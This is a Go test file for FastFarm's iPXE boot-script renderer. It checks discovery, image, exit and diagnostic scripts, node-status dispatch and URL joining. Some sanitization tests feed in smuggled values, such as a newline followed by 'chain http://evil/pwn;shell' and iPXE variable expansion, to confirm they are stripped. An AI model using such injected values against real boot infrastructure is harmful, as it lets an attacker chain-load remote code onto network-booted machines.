package pxe

import (
	"strings"
	"testing"

	"github.com/svyourmom/fastfarm/internal/core"
)

func TestRenderDiscovery(t *testing.T) {
	got := RenderDiscovery(DiscoveryParams{
		BaseURL:    "http://192.168.1.50:8080",
		KernelPath: "/assets/discovery/vmlinuz",
		InitrdPath: "/assets/discovery/initrd.img",
		KernelArgs: "console=ttyS0 fastfarm.role=discovery",
	})
	want := "#!ipxe\n" +
		"kernel http://192.168.1.50:8080/assets/discovery/vmlinuz console=ttyS0 fastfarm.role=discovery\n" +
		"initrd http://192.168.1.50:8080/assets/discovery/initrd.img\n" +
		"boot"
	if got != want {
		t.Fatalf("discovery script mismatch\ngot:\n%s\nwant:\n%s", got, want)
	}
}

func TestRenderDiscoveryNoArgs(t *testing.T) {
	got := RenderDiscovery(DiscoveryParams{
		BaseURL:    "http://10.0.0.5:8080",
		KernelPath: "assets/discovery/vmlinuz", // no leading slash
		InitrdPath: "assets/discovery/initrd.img",
	})
	want := "#!ipxe\n" +
		"kernel http://10.0.0.5:8080/assets/discovery/vmlinuz\n" +
		"initrd http://10.0.0.5:8080/assets/discovery/initrd.img\n" +
		"boot"
	if got != want {
		t.Fatalf("got:\n%s\nwant:\n%s", got, want)
	}
	if strings.Contains(got, "kernel http://10.0.0.5:8080/assets/discovery/vmlinuz ") {
		t.Fatal("trailing space after URL when args empty")
	}
}

func TestRenderImageWithKernelArgs(t *testing.T) {
	got := RenderImage(ImageParams{
		KernelURL:  "http://192.168.1.50:8080/assets/img-42/vmlinuz",
		InitrdURL:  "http://192.168.1.50:8080/assets/img-42/initrd.img",
		RootfsURL:  "http://192.168.1.50:8080/assets/img-42/rootfs.squashfs",
		KernelArgs: "console=ttyS0 quiet",
	})
	want := "#!ipxe\n" +
		"kernel http://192.168.1.50:8080/assets/img-42/vmlinuz console=ttyS0 quiet rootfs=http://192.168.1.50:8080/assets/img-42/rootfs.squashfs\n" +
		"initrd http://192.168.1.50:8080/assets/img-42/initrd.img\n" +
		"boot"
	if got != want {
		t.Fatalf("image script mismatch\ngot:\n%s\nwant:\n%s", got, want)
	}
}

func TestRenderImageNoArgs(t *testing.T) {
	got := RenderImage(ImageParams{
		KernelURL: "http://h:8080/k",
		InitrdURL: "http://h:8080/i",
		RootfsURL: "http://h:8080/r.squashfs",
	})
	want := "#!ipxe\n" +
		"kernel http://h:8080/k rootfs=http://h:8080/r.squashfs\n" +
		"initrd http://h:8080/i\n" +
		"boot"
	if got != want {
		t.Fatalf("got:\n%s\nwant:\n%s", got, want)
	}
}

func TestRenderImageNoRootfs(t *testing.T) {
	got := RenderImage(ImageParams{
		KernelURL:  "http://h:8080/k",
		InitrdURL:  "http://h:8080/i",
		KernelArgs: "quiet",
	})
	want := "#!ipxe\nkernel http://h:8080/k quiet\ninitrd http://h:8080/i\nboot"
	if got != want {
		t.Fatalf("got:\n%s\nwant:\n%s", got, want)
	}
}

func TestRenderExitExact(t *testing.T) {
	// DESIGN_SPEC §4: disabled → exactly "#!ipxe\nexit", no trailing newline.
	got := RenderExit()
	if got != "#!ipxe\nexit" {
		t.Fatalf("disabled script must be exactly %q, got %q", "#!ipxe\nexit", got)
	}
	if strings.HasSuffix(got, "\n") {
		t.Fatal("exit script must not have a trailing newline")
	}
}

func TestScriptArchMissingKind(t *testing.T) {
	if ScriptArchMissing != "arch_missing" {
		t.Errorf("ScriptArchMissing = %q, want %q", ScriptArchMissing, "arch_missing")
	}
}

func TestRenderArchMissing(t *testing.T) {
	got := RenderArchMissing("i386", []string{"x86_64"})
	want := "#!ipxe\n" +
		"echo FastFarm: no bootable image for architecture \"i386\"\n" +
		"echo Supported architectures: x86_64, arm64\n" +
		"echo Discovery images staged: x86_64\n" +
		"exit 1"
	if got != want {
		t.Fatalf("arch-missing script mismatch\ngot:\n%s\nwant:\n%s", got, want)
	}
	if strings.HasSuffix(got, "\n") {
		t.Fatal("arch-missing script must not have a trailing newline")
	}
}

func TestRenderArchMissingAllStaged(t *testing.T) {
	got := RenderArchMissing("arm32", []string{"x86_64", "arm64"})
	for _, want := range []string{
		"echo FastFarm: no bootable image for architecture \"arm32\"\n",
		"echo Discovery images staged: x86_64, arm64\n",
		"exit 1",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("arch-missing script missing %q:\n%s", want, got)
		}
	}
}

func TestRenderArchMissingNothingStaged(t *testing.T) {
	got := RenderArchMissing("arm64", nil)
	if !strings.Contains(got, "echo No Discovery images are staged on this server\n") {
		t.Errorf("empty-staged diagnostic line not rendered:\n%s", got)
	}
	if !strings.HasSuffix(got, "exit 1") {
		t.Errorf("arch-missing script must end with exit 1:\n%s", got)
	}
}

func TestRenderArchMissingSanitizesInput(t *testing.T) {
	// Untrusted ?arch= values containing newlines, semicolons, operators, or
	// iPXE variable expansion must never inject extra script lines or commands.
	got := RenderArchMissing("i386\nchain http://evil/pwn;shell && ${net0/mac}", []string{"x86_64"})
	lines := strings.Split(got, "\n")
	if len(lines) != 5 {
		t.Fatalf("expected exactly 5 lines (no injected newline), got %d:\n%s", len(lines), got)
	}
	for _, bad := range []string{";", "&&", "||", "${", "\r"} {
		if strings.Contains(lines[1], bad) {
			t.Errorf("echo line retained unsafe token %q: %s", bad, lines[1])
		}
	}

	// Oversized values are capped at maxDiagnosticArchLen.
	longGot := RenderArchMissing(strings.Repeat("a", 200), []string{"x86_64"})
	wantPrefix := `echo FastFarm: no bootable image for architecture "` + strings.Repeat("a", maxDiagnosticArchLen) + `"`
	if !strings.Contains(longGot, wantPrefix) {
		t.Errorf("oversized arch not capped to %d chars:\n%s", maxDiagnosticArchLen, longGot)
	}
}

func TestRenderBuildWait(t *testing.T) {
	got := RenderBuildWait("k8s-nvidia-x86_64", "http://h:8080/boot/aa:bb.cc:dd:ee:ff:00.ipxe", 30)
	want := "#!ipxe\n" +
		"echo FastFarm: building image \"k8s-nvidia-x86_64\" -- retrying in 30s...\n" +
		"sleep 30\n" +
		"chain http://h:8080/boot/aa:bb.cc:dd:ee:ff:00.ipxe"
	if got != want {
		t.Fatalf("build-wait script mismatch\ngot:\n%s\nwant:\n%s", got, want)
	}
	if ScriptBuildWait != "build_wait" {
		t.Errorf("ScriptBuildWait = %q, want build_wait", ScriptBuildWait)
	}
}

func TestRenderBuildWaitDefaultsAndSanitizes(t *testing.T) {
	got := RenderBuildWait("bad\nchain http://evil/pwn;${net0/mac}", "http://h:8080/boot/node.ipxe", 0)
	want := "#!ipxe\n" +
		"echo FastFarm: building image \"bad?chain?http???evil?pwn???net0?mac?\" -- retrying in 30s...\n" +
		"sleep 30\n" +
		"chain http://h:8080/boot/node.ipxe"
	if got != want {
		t.Fatalf("sanitized/default build-wait script mismatch\ngot:\n%s\nwant:\n%s", got, want)
	}
	if lines := strings.Split(got, "\n"); len(lines) != 4 {
		t.Fatalf("hostile image name injected script lines: %q", got)
	}
}

func TestRenderBuildWaitSanitizesRetryURL(t *testing.T) {
	const base = "http://h:8080/boot/node.ipxe"
	for _, tc := range []struct {
		name     string
		retryURL string
		want     string
	}{
		{name: "newline", retryURL: base + "\nboot", want: base},
		{name: "space", retryURL: base + " boot", want: base},
		{name: "semicolon", retryURL: base + ";shell", want: base},
		{name: "query separator", retryURL: base + "?arch=x86_64&evil=foo", want: base + "?arch=x86_64"},
		{name: "variable expansion", retryURL: base + "?arch=x86_64${net0/mac}", want: base + "?arch=x86_64"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got := RenderBuildWait("image", tc.retryURL, 30)
			lines := strings.Split(got, "\n")
			if len(lines) != 4 {
				t.Fatalf("hostile retry URL injected lines: %q", got)
			}
			if lines[3] != "chain "+tc.want {
				t.Errorf("chain line = %q, want %q", lines[3], "chain "+tc.want)
			}
		})
	}
}

func TestRenderScriptDispatch(t *testing.T) {
	disc := DiscoveryParams{BaseURL: "http://b:8080", KernelPath: "/d/k", InitrdPath: "/d/i"}
	img := ImageParams{KernelURL: "http://b:8080/k", InitrdURL: "http://b:8080/i", RootfsURL: "http://b:8080/r"}

	if got := RenderScript(ScriptDiscovery, disc, img); got != RenderDiscovery(disc) {
		t.Fatal("discovery kind did not render discovery script")
	}
	if got := RenderScript(ScriptImage, disc, img); got != RenderImage(img) {
		t.Fatal("image kind did not render image script")
	}
	if got := RenderScript(ScriptExit, disc, img); got != "#!ipxe\nexit" {
		t.Fatal("exit kind did not render exit script")
	}
	// Unrecognized kind falls back to discovery (unknown MAC → Discovery OS).
	if got := RenderScript(ScriptKind("bogus"), disc, img); got != RenderDiscovery(disc) {
		t.Fatal("unknown kind did not fall back to discovery script")
	}
}

func TestResolveKind(t *testing.T) {
	tests := []struct {
		name     string
		status   core.NodeStatus
		hasImage bool
		want     ScriptKind
	}{
		{"disabled exits to local disk", core.StatusDisabled, true, ScriptExit},
		{"disabled exits even without image", core.StatusDisabled, false, ScriptExit},
		{"known node with image boots image", core.StatusBooting, true, ScriptImage},
		{"online node with image boots image", core.StatusOnline, true, ScriptImage},
		{"offline node with image boots image", core.StatusOffline, true, ScriptImage},
		{"unknown MAC (discovering) falls to discovery", core.StatusDiscovering, false, ScriptDiscovery},
		{"no image selected falls to discovery", core.StatusBooting, false, ScriptDiscovery},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			if got := ResolveKind(tc.status, tc.hasImage); got != tc.want {
				t.Fatalf("ResolveKind(%q, %v) = %q, want %q", tc.status, tc.hasImage, got, tc.want)
			}
		})
	}
}

func TestJoinURL(t *testing.T) {
	tests := []struct{ base, p, want string }{
		{"http://h:8080", "/a/b", "http://h:8080/a/b"},
		{"http://h:8080/", "/a/b", "http://h:8080/a/b"},
		{"http://h:8080", "a/b", "http://h:8080/a/b"},
		{"http://h:8080/", "", "http://h:8080/"},
		{"http://h:8080", "http://other/x", "http://other/x"}, // absolute passes through
	}
	for _, tc := range tests {
		if got := JoinURL(tc.base, tc.p); got != tc.want {
			t.Fatalf("JoinURL(%q, %q) = %q, want %q", tc.base, tc.p, got, tc.want)
		}
	}
}
